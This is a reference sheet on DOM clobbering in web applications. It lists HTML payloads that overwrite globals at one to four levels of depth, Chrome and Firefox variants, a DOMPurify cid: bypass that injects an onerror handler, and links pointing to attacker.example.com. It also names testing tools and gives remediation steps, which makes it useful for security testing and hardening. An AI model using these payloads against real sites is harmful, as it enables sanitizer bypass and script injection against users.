# DOM Clobbering Overview

## What Is DOM Clobbering

Named HTML elements leak into `window` scope — `id`/`name` attributes on `<a>`, `<form>`, `<img>`, `<iframe>` create global vars. No JS required. Exploitable when app reads `window.x` / `document.x` after rendering attacker-controlled HTML. Effective when `<script>` blocked by sanitizer/CSP but arbitrary HTML attributes allowed.

## Attack Surface

- HTML injection surface where JS injection blocked (CSP, sanitizer)
- Scripts referencing globals via `window.x`, `document.x`, or bare `x`
- Rich-text editors, hyperlink/URL fields rendering HTML permitting `id`/`name`
- Apps using DOMPurify or sanitizers allowlisting `id`/`name` on certain elements

## Clobbering Techniques by Depth

### 1-level: Clobber `window.x`

```html
<!-- window.x becomes the anchor element; window.x.toString() yields the href -->
<a id="x" href="https://attacker.example.com/payload">
```

### 2-level: Clobber `window.x.y` via HTMLCollection

```html
<!-- Two elements with same id create HTMLCollection; name= gives second-level property -->
<a id=x><a id=x name=y href="javascript:alert(1)">
```

### 2-level: Clobber `x.y.value` via form/output

```html
<!-- form id=x, output id=y → window.x.y.value returns "I've been clobbered" -->
<form id=x><output id=y>I've been clobbered</output>
```

### 3-level: Clobber `window.x.y.z` via nested forms

```html
<!-- window.x = HTMLCollection of forms; window.x.y = second form; window.x.y.z = input -->
<form id=x name=y><input id=z></form>
<form id=x></form>
```

### 4-level: Clobber `a.b.c.d` via iframe srcdoc chains

```html
<!-- Nested iframes build arbitrary-depth property chains via srcdoc -->
<iframe name=a srcdoc="
<iframe srcdoc='<a id=c name=d href=cid:Clobbered>test</a><a id=c>' name=b>"></iframe>
```

### forEach clobbering (Chrome only)

```html
<!-- window.x.y = HTMLCollection; forEach iterates named elements -->
<form id=x><input id=y name=z><input id=y></form>
<!-- x.y.forEach(element => alert(element)) -->
```

### Clobber `document.getElementById()` result

```html
<!-- html/body/svg with matching id shadows getElementById in some contexts -->
<html id="cdnDomain">clobbered</html>
<svg><body id=cdnDomain>clobbered</body></svg>
```

### Clobber `x.username` / `x.password`

```html
<!-- FTP-scheme href exposes username and password as named properties -->
<a id=x href="ftp:AttackerUser:AttackerPassword@attacker.example.com">
```

### Browser-specific variants

**Firefox only:**
```html
<base href=a:abc><a id=x href="Firefox<>">
```

**Chrome only:**
```html
<base href="a://Clobbered<>"><a id=x name=x><a id=x name=xyz href=123>
```

## DOMPurify `cid:` Protocol Bypass

`cid:` protocol allowed in `href` (email compatibility). Unlike other protocols, `cid:` doesn't encode double quotes → attribute injection:

```html
<!-- Unencoded " breaks out of attribute context into event handler -->
<a id=defaultAvatar><a id=defaultAvatar name=avatar href="cid:&quot;onerror=alert(1)//">
```

## Tools

| Tool | Description |
|------|-------------|
| [domclob.xyz](https://domclob.xyz/domc_markups/list) | Payload list (SoheilKhodayari/DOMClobbering) |
| [Dom-Explorer](https://github.com/yeswehack/Dom-Explorer) | HTML parser/sanitizer testing for bypass payloads |
| [DOM Invader (Caido)](https://portswigger.net/burp/documentation/desktop/tools/dom-invader/dom-clobbering) | Automated clobberable sink detection via canary injection |

## Remediation

- Strip `id`/`name` from all elements during sanitization (or strict allowlist of safe IDs)
- `Object.freeze()` on critical global objects
- Avoid global variable shortcuts; use `document.getElementById()` with validation
- `base-uri` CSP directive to block `<base>` injection
- DOMPurify version ≥ 3.1.6 for form-based clobbering fix
